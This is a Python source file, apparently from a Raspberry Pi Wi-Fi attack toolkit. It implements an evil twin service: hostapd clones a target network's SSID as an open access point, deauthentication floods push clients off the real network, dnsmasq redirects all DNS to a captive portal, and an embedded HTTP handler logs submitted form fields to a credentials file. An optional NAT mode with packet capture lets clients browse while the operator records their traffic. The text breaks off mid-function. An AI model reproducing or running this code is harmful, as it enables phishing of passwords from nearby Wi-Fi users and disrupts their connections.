"""
dragonfly/services/evil_twin_service.py - Evil Twin AP and captive portal service.

Orchestrates hostapd, dnsmasq, iptables, the local HTTP server, and optional
deauth. Order matters: the AP interface is released from NetworkManager,
prepared, and verified before starting hostapd; the IP address is assigned
afterward without bringing the link down again. Deauth starts only once the
AP is confirmed active.
"""

from __future__ import annotations

import ipaddress
import json
import os
import shutil
import subprocess
import sys
import threading
import time

from dragonfly.config import BASE_DIR_EVIL, DIR_EVIL_PORTALS
from dragonfly.core.network_manager import release_device, restore_device
from dragonfly.core.process_manager import ProcessManager
from dragonfly.core.routing import (
    choose_gateway,
    find_upstream,
    get_dns_servers,
    get_interface_ipv4,
    get_primary_upstream_iface,
    get_upstream_info_for_iface,
)
from dragonfly.core.session import SessionManager
from dragonfly.core.subprocess_utils import safe_popen, safe_run
from dragonfly.core.wifi_interfaces import (
    get_interface_info,
    get_interface_type,
    get_supported_bands,
    share_phy,
    supports_ap,
)
from dragonfly.services.wifi_service import WiFiService

GATEWAY = "10.0.0.1"
GATEWAY_CIDR = "10.0.0.1/24"
# The system may run its own dnsmasq on 0.0.0.0:53. To avoid stopping or
# restarting it, captive DNS runs on a non-standard port and client queries
# are redirected with DNAT.
DNS_PORT = 5354
NAT_CHAIN = "DF_EVIL_NAT"
INPUT_CHAIN = "DF_EVIL_IN"
POST_CHAIN = "DF_EVIL_POST"
FORWARD_CHAIN = "DF_EVIL_FWD"
_INTERNET_PREFIX = "EvilTwin-NAT"
_TCPDUMP_CANDIDATES = (
    "/usr/sbin/tcpdump",
    "/usr/bin/tcpdump",
    "/sbin/tcpdump",
)

_CAPTURE_SCRIPT_TEMPLATE = '''#!/usr/bin/env python3
import http.server, urllib.parse, os
from datetime import datetime

LOG = __CRED_LOG__

class CaptivePortalHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        parsed_path = urllib.parse.urlparse(self.path)
        if parsed_path.query:
            try:
                params = urllib.parse.parse_qs(parsed_path.query)
                with open(LOG, "a") as f:
                    f.write(f"[{datetime.now()}] IP:{self.client_address[0]} DATA_GET:{params}\\n")
                    f.flush(); os.fsync(f.fileno())
            except Exception: pass

        if parsed_path.path == "/":
            self.path = "/index.html"

        local_path = self.translate_path(self.path)
        if not os.path.isfile(local_path):
            if self.path == "/index.html":
                self.send_response(200)
                self.send_header('Content-type', 'text/html')
                self.end_headers()
                self.wfile.write(b"<html><body><h2>Error: index.html does not exist.</h2></body></html>")
                return
            self.send_response(302)
            self.send_header("Location", "http://10.0.0.1/index.html")
            self.end_headers()
            return
        return super().do_GET()

    def do_POST(self):
        try:
            length = int(self.headers.get("Content-Length", 0))
            data = self.rfile.read(length).decode("utf-8", "ignore")
            params = urllib.parse.parse_qs(data)
            with open(LOG, "a") as f:
                f.write(f"[{datetime.now()}] IP:{self.client_address[0]} CREDENTIALS:{params}\\n")
                f.flush(); os.fsync(f.fileno())
        except Exception: pass

        self.send_response(302)
        self.send_header("Location", "http://10.0.0.1/success.html")
        self.end_headers()

    def log_message(self, format, *args): pass

if __name__ == "__main__":
    os.chdir(__TMP_WEB__)
    class ThreadedServer(http.server.ThreadingHTTPServer):
        allow_reuse_address = True
    with ThreadedServer(("0.0.0.0", 80), CaptivePortalHandler) as httpd:
        httpd.serve_forever()
'''


class EvilTwinService:
    """
    Manages Rogue AP setup, HTTP captive portal, and NAT access point sessions.
    """

    def __init__(self, process_manager: ProcessManager = None, wifi_service: WiFiService = None):
        self.pm = process_manager or ProcessManager()
        self.wifi = wifi_service or WiFiService(process_manager=self.pm)
        self.is_running = False
        self._stop_event = threading.Event()
        self._worker_thread = None
        self.active_session_dir = None
        self.multi_deauth = None
        self._log_handles = []
        self._iptables_iface = None
        self._tmp_web = None
        self._mode = None
        self._upstream_iface = None
        self._gateway = GATEWAY
        self._ap_subnet = "10.0.0.0/24"
        self._sysctl_state = {}
        self._capture_started = False
        self._ap_prepared = False

    # ------------------------------------------------------------------
    # Portals and configuration
    # ------------------------------------------------------------------

    @staticmethod
    def list_portals():
        """
        Scans the portals folder and returns directories containing a valid index.html.
        """
        if not os.path.exists(DIR_EVIL_PORTALS):
            return []
        portals = []
        try:
            for item in os.listdir(DIR_EVIL_PORTALS):
                p_dir = os.path.join(DIR_EVIL_PORTALS, item)
                if os.path.isdir(p_dir) and os.path.exists(os.path.join(p_dir, "index.html")):
                    portals.append(item)
            return sorted(portals)
        except Exception:
            return []

    @staticmethod
    def infer_hw_mode(channel) -> str:
        """``hw_mode=a`` for 5 GHz and ``g`` for 2.4 GHz."""
        try:
            channel_number = int(channel)
        except (TypeError, ValueError):
            channel_number = 1
        return "a" if channel_number > 14 else "g"

    @staticmethod
    def sanitize_ssid(ssid) -> str:
        """Strips line breaks that would corrupt the hostapd config file."""
        value = str(ssid or "").replace("\r", " ").replace("\n", " ").strip()
        return value or "FreeWiFi"

    @staticmethod
    def validate_ssid(ssid) -> str:
        """
        Validates an SSID for hostapd: 1-32 UTF-8 bytes and no control chars.

        Returns the cleaned SSID or raises ``ValueError`` with a touchscreen-friendly message.
        """
        value = str(ssid or "").replace("\r", " ").replace("\n", " ").strip()
        if not value:
            raise ValueError("SSID cannot be empty.")
        if any(ord(char) < 32 for char in value):
            raise ValueError("SSID contains control characters.")
        if len(value.encode("utf-8")) > 32:
            raise ValueError("SSID exceeds the 32-byte WiFi limit.")
        return value

    @classmethod
    def build_hostapd_config(cls, ap_iface: str, target_net: dict, channel=None,
                             internet_mode: bool = False,
                             country_code: str | None = None) -> str:
        """Builds an open hostapd configuration valid for the selected band."""
        try:
            channel_number = int(channel if channel is not None else target_net.get("ch") or 1)
        except (TypeError, ValueError):
            channel_number = 1
        ssid = cls.sanitize_ssid(target_net.get("essid"))
        lines = [
            f"interface={ap_iface}",
            "driver=nl80211",
            f"ssid={ssid}",
            f"hw_mode={cls.infer_hw_mode(channel_number)}",
            f"channel={channel_number}",
            "macaddr_acl=0",
            "auth_algs=1",
            "wpa=0",
            "ignore_broadcast_ssid=0",
        ]
        if any(ord(char) > 127 for char in ssid):
            lines.append("utf8_ssid=1")
        if internet_mode:
            # Clients must not talk to each other; only route out via NAT.
            lines.append("ap_isolate=1")
            lines.append("ctrl_interface=/var/run/hostapd")
            lines.append("ctrl_interface_group=0")
            if channel_number > 14:
                lines.append(f"country_code={country_code or 'SV'}")
                lines.append("ieee80211d=1")
        return "\n".join(lines) + "\n"

    @staticmethod
    def build_dnsmasq_config(ap_iface: str, gateway: str = GATEWAY,
                             internet_mode: bool = False,
                             upstream_dns=None,
                             lease_file: str | None = None) -> str:
        """DHCP + DNS for the AP, either captive portal or real Internet forwarding.

        DNS runs on ``DNS_PORT`` rather than 53 because the system may have
        dnsmasq/systemd-resolved bound to the standard port. DNAT rules in
        ``_install_iptables`` redirect client queries.
        """
        if not internet_mode:
            config = (
                f"interface={ap_iface}\n"
                "except-interface=lo\n"
                "bind-interfaces\n"
                f"listen-address={GATEWAY}\n"
                f"port={DNS_PORT}\n"
                "dhcp-range=10.0.0.10,10.0.0.250,12h\n"
                f"dhcp-option=3,{GATEWAY}\n"
                f"dhcp-option=6,{GATEWAY}\n"
                f"address=/#/{GATEWAY}\n"
                "no-hosts\n"
                "no-resolv\n"
                "dhcp-authoritative\n"
                "log-dhcp\n"
            )
            if lease_file:
                config += f"dhcp-leasefile={lease_file}\n"
            return config

        try:
            interface = ipaddress.IPv4Interface(f"{gateway}/24")
        except ValueError as exc:
            raise RuntimeError(f"Invalid IPv4 gateway: {gateway}") from exc
        network = interface.network
        first_host = network.network_address + 10
        last_host = network.network_address + 250
        dns_servers = [server for server in (upstream_dns or []) if server]
        if not dns_servers:
            dns_servers = list(get_dns_servers())

        lines = [
            f"interface={ap_iface}",
            "except-interface=lo",
            "bind-interfaces",
            f"listen-address={gateway}",
            f"port={DNS_PORT}",
            f"dhcp-range={first_host},{last_host},255.255.255.0,12h",
            f"dhcp-option=3,{gateway}",
            f"dhcp-option=6,{gateway}",
            "no-hosts",
            "no-resolv",
            "domain-needed",
            "bogus-priv",
            "dhcp-authoritative",
            "log-dhcp",
            "cache-size=1000",
        ]
        for server in dns_servers[:3]:
            lines.append(f"server={server}")
        if lease_file:
            lines.append(f"dhcp-leasefile={lease_file}")
        return "\n".join(lines) + "\n"

    # ------------------------------------------------------------------
    # Public API
    # ------------------------------------------------------------------

    def start_evil_twin(self, ap_iface: str, mon_deauth: str, target_net: dict, portal_name: str,
                        deauth_mode: str = "broadcast", client_mac: str = None,
                        on_output=None, on_cred=None):
        """
        Starts the Evil Twin session with an access point and parallel deauth.
        """
        self._stop_event.clear()
        self.is_running = True

        def runner():
            log = on_output or (lambda _msg: None)
            session_dir = None
            tmp_web = None
            monitors = [mon_deauth] if mon_deauth else []
            try:
                session_dir, tmp_web, cred_log = self._prepare_session(portal_name, log)
                log(f"[*] Starting Evil Twin for: {target_net.get('essid', 'Unknown')}")
                log(f"[*] Session saved to: {session_dir}")

                self._cleanup_previous_processes()
                self._cleanup_iptables()

                self._prepare_ap(ap_iface, target_net, monitors, session_dir, log)
                self._start_dnsmasq(ap_iface, session_dir, log)
                self._install_iptables(ap_iface)
                self._start_web(tmp_web, session_dir, log)

                try:
                    self._start_single_deauth(mon_deauth, ap_iface, target_net, deauth_mode, client_mac, log)
                except Exception as exc:
                    log(f"[!] AP active, but deauth is unavailable: {exc}")

                log("[+] AP and captive portal server active.")
                log("[*] Listening for incoming form submissions...")
                self._credential_loop(cred_log, log, on_cred)

            except Exception as exc:
                log(f"[!] Evil Twin aborted: {exc}")
            finally:
                self._cleanup(session_dir, ap_iface, monitors, log)
                log("[+] Evil Twin stopped and network restored.")
                self.is_running = False

        self._worker_thread = threading.Thread(target=runner, daemon=True)
        self._worker_thread.start()
        return self._worker_thread

    def start_evil_twin_dual(self, ap_iface: str, mon1: str, mon2: str,
                             ap_net: dict, target1: dict, target2: dict, portal_name: str,
                             on_output=None, on_cred=None):
        """
        Starts Evil Twin with an AP on ap_iface and dual deauth on mon1 and mon2.
        """
        self._stop_event.clear()
        self.is_running = True

        def runner():
            log = on_output or (lambda _msg: None)
            session_dir = None
            tmp_web = None
            monitors = [mon1, mon2]
            try:
                if not mon1 or not mon2 or mon1 == mon2:
                    raise RuntimeError("Two distinct monitor interfaces are required.")
                session_dir, tmp_web, cred_log = self._prepare_session(portal_name, log)
                log(f"[*] Starting Dual Evil Twin (AP: {ap_net.get('essid', 'Unknown')})")
                log(f"[*] Session saved to: {session_dir}")

                self._cleanup_previous_processes()
                self._cleanup_iptables()

                self._prepare_ap(ap_iface, ap_net, monitors, session_dir, log)
                self._start_dnsmasq(ap_iface, session_dir, log)
                self._install_iptables(ap_iface)
                self._start_web(tmp_web, session_dir, log)

                try:
                    self.multi_deauth = self.wifi.start_dual_deauth(
                        mon1, mon2, target1, target2, burst="0", callback=log
                    )
                except Exception as exc:
                    log(f"[!] AP active, but dual deauth is unavailable: {exc}")

                log("[+] AP and captive portal server active with Dual Deauth.")
                log("[*] Listening for incoming form submissions...")
                self._credential_loop(cred_log, log, on_cred)

            except Exception as exc:
                log(f"[!] Dual Evil Twin aborted: {exc}")
            finally:
                self._cleanup(session_dir, ap_iface, monitors, log)
                log("[+] Dual Evil Twin stopped and network restored.")
                self.is_running = False

        self._worker_thread = threading.Thread(target=runner, daemon=True)
        self._worker_thread.start()
        return self._worker_thread

    def start_internet_ap(self, ap_iface: str, target_net: dict, upstream_iface=None,
                          deauth_mode: str = "none", mon_deauth: str = None,
                          mon_deauth2: str = None, deauth_targets=None,
                          capture: bool = False, on_output=None, on_client=None):
        """
        Starts an open Evil Twin AP with real Internet access via NAT.

        ``ap_iface`` is the radio broadcasting the AP; ``upstream_iface`` is the
        Internet uplink (WiFi or Ethernet). The AP and upstream never share a
        radio: on this hardware ``brcmfmac`` advertises AP+STA but does not emit
        a real AP on the secondary vif. ``deauth_mode`` may be ``none``,
        ``single``, or ``dual``; modes with deauth require independent monitor
        radios.
        """
        log = on_output or (lambda _msg: None)
        if self.is_running:
            log("[!] An Evil Twin is already active. Stop it before starting another.")
            return None

        self._stop_event.clear()
        self.is_running = True
        self._mode = "internet"

        def runner():
            session_dir = None
            monitors = []
            try:
                target = dict(target_net or {})
                target["essid"] = self.validate_ssid(target.get("essid"))
                try:
                    channel = int(target.get("ch") or 6)
                except (TypeError, ValueError):
                    channel = 6
                if channel < 1 or channel > 165:
                    raise RuntimeError(f"Invalid WiFi channel: {channel}")
                target["ch"] = channel

                # In automatic startup, do not use the interface holding the
                # primary route (usually wlan0/SSH) as the AP. If the operator
                # explicitly chose the role, honor it and warn about the risk.
                primary_upstream = get_primary_upstream_iface()
                if primary_upstream and primary_upstream == ap_iface:
                    if not upstream_iface:
                        raise RuntimeError(
                            f"{ap_iface} is the primary Internet uplink. "
                            "Choose another radio for the AP so SSH is not dropped."
                        )
                    log(
                        f"[!] {ap_iface} is the primary/SSH uplink and will be used "
                        "as AP by manual selection. Remote access on that "
                        "interface will be lost."
                    )

                upstream = self._resolve_upstream(ap_iface, upstream_iface)
                if not upstream:
                    raise RuntimeError(
                        "No Internet uplink distinct from the AP interface was detected."
                    )
                upstream_name = upstream["iface"]
                if upstream_name == ap_iface:
                    raise RuntimeError("AP and upstream cannot be the same interface.")
                if share_phy(ap_iface, upstream_name):
                    raise RuntimeError(
                        f"{ap_iface} and {upstream_name} share a radio. "
                        "Use another radio for the AP or for Internet."
                    )
                if not upstream.get("dns"):
                    upstream["dns"] = get_dns_servers(upstream_name)

                bands = get_supported_bands(ap_iface)
                if channel > 14 and not bands.get("5"):
                    log(f"[!] {ap_iface} does not support 5 GHz; falling back to channel 6.")
                    channel = 6
                    target["ch"] = channel
                elif 52 <= channel <= 144:
                    log("[!] Cloned channel is DFS; switching to channel 36 "
                        "to avoid CAC wait.")
                    channel = 36
                    target["ch"] = channel

                if deauth_mode not in ("none", "single", "dual"):
                    raise RuntimeError(f"Unknown deauth mode: {deauth_mode}")

                if deauth_mode != "none":
                    if not mon_deauth:
                        raise RuntimeError("Deauth mode requires a monitor interface.")
                    if get_interface_type(mon_deauth) != "monitor":
                        mon_deauth = self.wifi.enable_monitor_mode(mon_deauth)
                    monitors.append(mon_deauth)

                    if deauth_mode == "dual":
                        if not mon_deauth2 or mon_deauth2 == mon_deauth:
                            raise RuntimeError("Dual deauth requires two distinct monitor interfaces.")
                        if get_interface_type(mon_deauth2) != "monitor":
                            mon_deauth2 = self.wifi.enable_monitor_mode(mon_deauth2)
                        monitors.append(mon_deauth2)

                for monitor in monitors:
                    if monitor == ap_iface or share_phy(monitor, ap_iface):
                        raise RuntimeError(
                            f"{monitor} shares a radio with AP {ap_iface}."
                        )
                    if monitor == upstream_name or share_phy(monitor, upstream_name):
                        raise RuntimeError(
                            f"{monitor} shares a radio with upstream {upstream_name}."
                        )

                gateway_info = choose_gateway(upstream_name)
                gateway = gateway_info["gateway"]
                self._upstream_iface = upstream_name
                self._gateway = gateway
                self._ap_subnet = gateway_info["network"]

                session_dir = self._prepare_internet_session(
                    ap_iface=ap_iface,
                    upstream=upstream,
                    target_net=target,
                    gateway_info=gateway_info,
                    deauth_mode=deauth_mode,
                    capture=capture,
                )
                log(f"[*] Evil Twin + Internet: SSID '{target['essid']}'")
                log(f"[*] AP {ap_iface} | Internet via {upstream_name} "
                    f"({upstream.get('ip', '?')}) | Gateway {gateway}")
                log(f"[*] Session saved to: {session_dir}")

                self._cleanup_previous_processes()
                self._cleanup_iptables()
                self._set_internet_sysctls(ap_iface, upstream_name, log)

                self._prepare_internet_ap(
                    ap_iface, target, monitors, session_dir, gateway, log
                )
                self._start_internet_dnsmasq(
                    ap_iface, session_dir, gateway, upstream, log
                )
                self._install_internet_iptables(
                    ap_iface, upstream_name, gateway, log
                )
                if capture:
                    self._start_capture(ap_iface, session_dir, log)

                if deauth_mode == "single":
                    try:
                        self._start_single_deauth(
                            mon_deauth, ap_iface, target, "broadcast", None, log
                        )
                    except Exception as exc:
                        log(f"[!] Internet AP active, but deauth failed: {exc}")
                elif deauth_mode == "dual":
                    targets = list(deauth_targets or [])
                    if len(targets) < 2:
                        raise RuntimeError("Dual deauth requires two target networks.")
                    try:
                        self.multi_deauth = self.wifi.start_dual_deauth(
                            mon_deauth, mon_deauth2, targets[0], targets[1],
                            burst="0", callback=log,
                        )
                        log("[+] Dual deauth active.")
                    except Exception as exc:
                        log(f"[!] Internet AP active, but dual deauth failed: {exc}")

                log("[+] Internet AP active. Clients browse through NAT.")
                log("[*] HTTPS is not decrypted; pcap capture contains encrypted traffic only.")
                self._internet_loop(
                    session_dir, ap_iface, upstream_name, log, on_client
                )

            except Exception as exc:
                log(f"[!] Evil Twin + Internet aborted: {exc}")
            finally:
                self._cleanup(session_dir, ap_iface, monitors, log)
                self._mode = None
                self._upstream_iface = None
                self._gateway = GATEWAY
                self._ap_subnet = "10.0.0.0/24"
                self.is_running = False
                log("[+] Evil Twin + Internet stopped and network restored.")

        self._worker_thread = threading.Thread(target=runner, daemon=True)
        self._worker_thread.start()
        return self._worker_thread

    def _resolve_upstream(self, ap_iface: str, requested=None):
        """Resolves the requested upstream or the best available uplink."""
        requested_iface = None
        if isinstance(requested, dict):
            requested_iface = requested.get("iface")
        elif requested:
            requested_iface = str(requested)

        # If the operator selected a specific interface, honor it. The
        # lowest-metric route is only used on automatic startup (no selection).
        if requested_iface:
            if requested_iface == ap_iface:
                return None
            route = get_upstream_info_for_iface(requested_iface)
            if route:
                return route
            interface = get_interface_ipv4(requested_iface)
            if interface is not None:
                return {
                    "iface": requested_iface,
                    "ip": str(interface.ip),
                    "cidr": str(interface),
                    "network": str(interface.network),
                    "gateway": None,
                    "metric": 0,
                    "src": str(interface.ip),
                    "raw": "",
                    "dns": get_dns_servers(requested_iface),
                }
            return None

        return find_upstream(ap_iface=ap_iface)

    def stop_evil_twin(self):
        """Signals the Evil Twin attack to stop."""
        self._stop_event.set()
        if self.multi_deauth:
            try:
                self.multi_deauth.stop()
            except Exception:
                pass
            self.multi_deauth = None
        try:
            self.wifi.stop_deauth_attack()
        except Exception:
            pass
        try:
            self.pm.terminate_proc("capture", timeout=2)
        except Exception:
            pass
        self.is_running = False

    def wait_until_stopped(self, timeout: float = 25.0) -> bool:
        """Waits for the cleanup thread to finish. True if no longer active."""
        worker = self._worker_thread
        if worker and worker.is_alive():
            worker.join(timeout)
            return not worker.is_alive()
        return True

    @classmethod
    def capture_available(cls) -> bool:
        """True if ``tcpdump`` is available for optional traffic capture."""
        return bool(cls._find_tcpdump())

    def list_saved_sessions(self):
        """Returns saved Evil Twin audit sessions."""
        return SessionManager.list_sessions(BASE_DIR_EVIL)

    def read_credentials(self, session_name: str) -> str:
        """Reads the credentials.log file from a session."""
        log_file = os.path.join(BASE_DIR_EVIL, session_name, "credentials.log")
        return SessionManager.read_file(log_file)

    # ------------------------------------------------------------------
    # Session and AP preparation
    # ------------------------------------------------------------------

    def _prepare_session(self, portal_name: str, log):
        """Creates the session, copies the portal, and generates the capture server."""
        portal_source = os.path.join(DIR_EVIL_PORTALS, portal_name)
        if not os.path.isdir(portal_source) or not os.path.isfile(os.path.join(portal_source, "index.html")):
            raise RuntimeError(f"Portal '{portal_name}' does not exist or has no index.html.")

        session_dir = SessionManager.create_session(BASE_DIR_EVIL)
        self.active_session_dir = session_dir
        timestamp = os.path.basename(session_dir).replace("Audit-", "")
        tmp_web = f"/tmp/evil_twin_web_{timestamp}"
        self._tmp_web = tmp_web
        os.makedirs(tmp_web, exist_ok=True)
        shutil.copytree(portal_source, tmp_web, dirs_exist_ok=True)

        cred_log = os.path.join(session_dir, "credentials.log")
        capture_script = (
            _CAPTURE_SCRIPT_TEMPLATE
            .replace("__CRED_LOG__", json.dumps(cred_log))
            .replace("__TMP_WEB__", json.dumps(tmp_web))
        )
        with open(os.path.join(tmp_web, "capture.py"), "w") as handle:
            handle.write(capture_script)

        success_path = os.path.join(tmp_web, "success.html")
        if not os.path.exists(success_path):
            with open(success_path, "w") as handle:
                handle.write(
                    '<html><body style="background:#0b1a2a;color:#fff;text-align:center;'
                    'font-family:sans-serif;margin-top:20vh;"><h2>Connection Restored</h2>'
                    '<p>You may now close this window.</p></body></html>'
                )

        return session_dir, tmp_web, cred_log

    def _prepare_ap(self, ap_iface: str, target_net: dict, monitor_ifaces, session_dir: str, log):
        """Releases, prepares, and verifies the AP interface before starting hostapd."""
        if not ap_iface:
            raise RuntimeError("No AP interface selected.")
        if not supports_ap(ap_iface):
            raise RuntimeError(f"{ap_iface} does not support AP mode.")
        for monitor in monitor_ifaces:
            if monitor and (monitor == ap_iface or share_phy(monitor, ap_iface)):
                raise RuntimeError(
                    f"{ap_iface} and {monitor} share the same radio. "
                    "Use two independent adapters for AP + monitor."
                )

        self._ap_prepared = True
        if not release_device(ap_iface):
            log(f"[!] NetworkManager did not confirm releasing {ap_iface}; continuing anyway.")

        # Leave the interface clean and down: hostapd will bring it up in AP mode.
        safe_run(["sudo", "ip", "link", "set", ap_iface, "down"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
        safe_run(["sudo", "iw", "dev", ap_iface, "set", "type", "managed"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
        safe_run(["sudo", "ip", "addr", "flush", "dev", ap_iface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)

        hostapd_conf = os.path.join(session_dir, "hostapd.conf")
        with open(hostapd_conf, "w") as handle:
            handle.write(self.build_hostapd_config(ap_iface, target_net))

        log_path = os.path.join(session_dir, "hostapd.log")
        proc = self._start_logged("hostapd", ["sudo", "hostapd", hostapd_conf], log_path)
        ok, detail = self._wait_for_hostapd(proc, ap_iface, target_net.get("essid"), log_path)
        if not ok:
            self.pm.terminate_proc("hostapd", timeout=2)
            last_line = self._last_line(detail)
            raise RuntimeError(f"hostapd failed to bring up the AP on {ap_iface}.{last_line}")

        # Assign the IP once the AP is active and WITHOUT bringing the link down.
        safe_run(["sudo", "ip", "link", "set", ap_iface, "up"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
        result = safe_run(
            ["sudo", "ip", "addr", "replace", GATEWAY_CIDR, "dev", ap_iface],
            capture_output=True,
            text=True,
            timeout=4,
        )
        if result.returncode != 0:
            raise RuntimeError(f"Failed to assign {GATEWAY_CIDR} to {ap_iface}: {(result.stderr or '').strip()}")

        channel = target_net.get("ch", "?")
        mode = self.infer_hw_mode(channel)
        log(f"[+] AP '{self.sanitize_ssid(target_net.get('essid'))}' active on {ap_iface} "
            f"(channel {channel}, hw_mode={mode}).")

    def _prepare_internet_session(self, ap_iface: str, upstream: dict,
                                  target_net: dict, gateway_info: dict,
                                  deauth_mode: str, capture: bool) -> str:
        """Creates the session and stores the Internet AP configuration."""
        session_dir = SessionManager.create_session(
            BASE_DIR_EVIL, prefix=_INTERNET_PREFIX
        )
        self.active_session_dir = session_dir

        lease_file = os.path.join(session_dir, "dnsmasq.leases")
        try:
            with open(lease_file, "a", encoding="utf-8"):
                pass
            os.chmod(lease_file, 0o666)
        except OSError:
            pass

        metadata = {
            "mode": "evil_twin_internet",
            "started": time.strftime("%Y-%m-%d %H:%M:%S"),
            "ap_iface": ap_iface,
            "upstream": upstream,
            "gateway": gateway_info,
            "target_network": target_net,
            "deauth": deauth_mode,
            "capture": bool(capture),
            "note": (
                "Open AP with NAT. Clients browse through the Raspberry Pi. "
                "HTTPS traffic is not decrypted."
            ),
        }
        with open(os.path.join(session_dir, "session.json"), "w",
                  encoding="utf-8") as handle:
            json.dump(metadata, handle, indent=2, ensure_ascii=False)

        with open(os.path.join(session_dir, "README.txt"), "w",
                  encoding="utf-8") as handle:
            handle.write(
                "DragonFly - Evil Twin with Internet\n"
                "===================================\n\n"
                f"SSID: {target_net.get('essid')}\n"
                f"AP: {ap_iface}\n"
                f"Internet: {upstream.get('iface')} ({upstream.get('ip', '?')})\n"
                f"Client gateway: {gateway_info.get('gateway')}\n"
                f"Deauth: {deauth_mode}\n"
                f"Pcap capture: {'yes' if capture else 'no'}\n\n"
                "Clients receive DHCP/DNS from this AP and their IPv4 traffic exits\n"
                "via NAT through the upstream interface. HTTPS remains encrypted: the\n"
                "traffic.pcap file (if enabled) does not expose its contents.\n"
            )
        return session_dir

    def _prepare_internet_ap(self, ap_iface: str, target_net: dict,
                             monitor_ifaces, session_dir: str, gateway: str, log):
        """Prepares the AP radio and starts hostapd in open mode."""
        if not ap_iface:
            raise RuntimeError("No AP interface selected.")
        if not supports_ap(ap_iface):
            raise RuntimeError(f"{ap_iface} does not support AP mode.")
        for monitor in monitor_ifaces:
            if monitor and (monitor == ap_iface or share_phy(monitor, ap_iface)):
                raise RuntimeError(
                    f"{ap_iface} and {monitor} share the same radio. "
                    "Use two independent adapters for AP + monitor."
                )

        # From here on the interface may be modified; _cleanup must restore it
        # even if hostapd fails.
        self._ap_prepared = True

        # If a previous scan left this radio in monitor mode, restore it before
        # NetworkManager and hostapd fight over the device.
        if get_interface_type(ap_iface) == "monitor":
            try:
                self.wifi.disable_monitor_mode(ap_iface)
            except Exception as exc:
                log(f"[!] Could not exit monitor mode on {ap_iface}: {exc}")

        if not release_device(ap_iface):
            log(f"[!] NetworkManager did not confirm releasing {ap_iface}; continuing anyway.")

        safe_run(["sudo", "ip", "link", "set", ap_iface, "down"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
        safe_run(["sudo", "iw", "dev", ap_iface, "set", "type", "managed"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
        safe_run(["sudo", "ip", "addr", "flush", "dev", ap_iface],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)

        hostapd_conf = os.path.join(session_dir, "hostapd.conf")
        with open(hostapd_conf, "w", encoding="utf-8") as handle:
            handle.write(self.build_hostapd_config(
                ap_iface, target_net, internet_mode=True
            ))

        log_path = os.path.join(session_dir, "hostapd.log")
        proc = self._start_logged("hostapd", ["sudo", "hostapd", hostapd_conf], log_path)
        ok, detail = self._wait_for_hostapd(
            proc, ap_iface, target_net.get("essid"), log_path
        )
        if not ok:
            self.pm.terminate_proc("hostapd", timeout=2)
            last_line = self._last_line(detail)
            raise RuntimeError(f"hostapd failed to bring up the AP on {ap_iface}.{last_line}")

        safe_run(["sudo", "ip", "link", "set", ap_iface, "up"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=3)
        cidr = f"{gateway}/24"
        result = safe_run(
            ["sudo", "ip", "addr", "replace", cidr, "dev", ap_iface],
            capture_output=True,
            text=True,
            timeout=4,
        )
        if result.returncode != 0:
            raise RuntimeError(
                f"Failed to assign {cidr} to {ap_iface}: "
                f"{(result.stderr or '').strip()}"
            )

        channel = target_net.get("ch", "?")
        log(f"[+] AP '{self.sanitize_ssid(target_net.get('essid'))}' active on "
            f"{ap_iface} (channel {channel}, gateway {gateway}, open).")

    def _start_internet_dnsmasq(self, ap_iface: str, session_dir: str,
                                gateway: str, upstream: dict, log):
        """Starts dnsmasq with DHCP and real DNS forwarded to the upstream."""
        self.pm.terminate_proc("dnsmasq", timeout=2)
        ProcessManager.pkill("dnsmasq_evil.conf", full=True)
        ProcessManager.pkill(r"dnsmasq .*(?:Audit|Auditoria)-[^ ]*/dnsmasq\.conf", full=True)
        ProcessManager.pkill(
            r"dnsmasq .*EvilTwin-NAT-[^ ]*/dnsmasq\.conf", full=True
        )

        lease_file = os.path.join(session_dir, "dnsmasq.leases")
        conf_path = os.path.join(session_dir, "dnsmasq.conf")
        dns_servers = upstream.get("dns") or get_dns_servers(
            upstream.get("iface")
        )
        with open(conf_path, "w", encoding="utf-8") as handle:
            handle.write(self.build_dnsmasq_config(
                ap_iface,
                gateway=gateway,
                internet_mode=True,
                upstream_dns=dns_servers,
                lease_file=lease_file,
            ))

        log_path = os.path.join(session_dir, "dnsmasq.log")
        proc = self._start_logged(
            "dnsmasq", ["sudo", "dnsmasq", "-C", conf_path, "-d"], log_path
        )
        time.sleep(1.2)
        if proc.poll() is not None:
            detail = self._read_log(log_path)
            hint = ""
            if "address already in use" in detail.lower():
                hint = (
                    f" Another service is using DNS port {DNS_PORT} "
                    "or DHCP port 67."
                )
            raise RuntimeError(
                f"dnsmasq exited on startup.{hint}{self._last_line(detail)}"
            )

        dns_text = ", ".join(dns_servers[:3]) or "system DNS"
        log(f"[+] dnsmasq active (DHCP {gateway}, real DNS -> {dns_text}).")

    def _wait_for_hostapd(self, proc, ap_iface: str, ssid, log_path: str, timeout: float = 12.0):
        """Waits for hostapd to log AP-ENABLED or for the interface type to become AP."""
        expected_ssid = self.sanitize_ssid(ssid)
        deadline = time.monotonic() + timeout
        last_log = ""
        while time.monotonic() < deadline:
            if proc.poll() is not None:
                return False, self._read_log(log_path)

            last_log = self._read_log(log_path)
            if "AP-ENABLED" in last_log:
                return True, last_log

            info = get_interface_info(ap_iface)
            if info.get("type") == "ap":
                current_ssid = info.get("ssid")
                if not current_ssid or current_ssid == expected_ssid:
                    return True, last_log
            elif get_interface_type(ap_iface) is None:
                # Without iw we cannot verify the interface type: give hostapd a margin.
                if "AP-ENABLED" in last_log:
                    return True, last_log
            time.sleep(0.5)
        return False, last_log

    def _start_dnsmasq(self, ap_iface: str, session_dir: str, log):
        """Starts dnsmasq with its own configuration and verifies it stays running."""
        self.pm.terminate_proc("dnsmasq", timeout=2)
        # Targeted cleanup of orphaned instances from previous runs.
        ProcessManager.pkill("dnsmasq_evil.conf", full=True)
        ProcessManager.pkill(r"dnsmasq .*(?:Audit|Auditoria)-[^ ]*/dnsmasq\.conf", full=True)

        conf_path = os.path.join(session_dir, "dnsmasq.conf")
        with open(conf_path, "w") as handle:
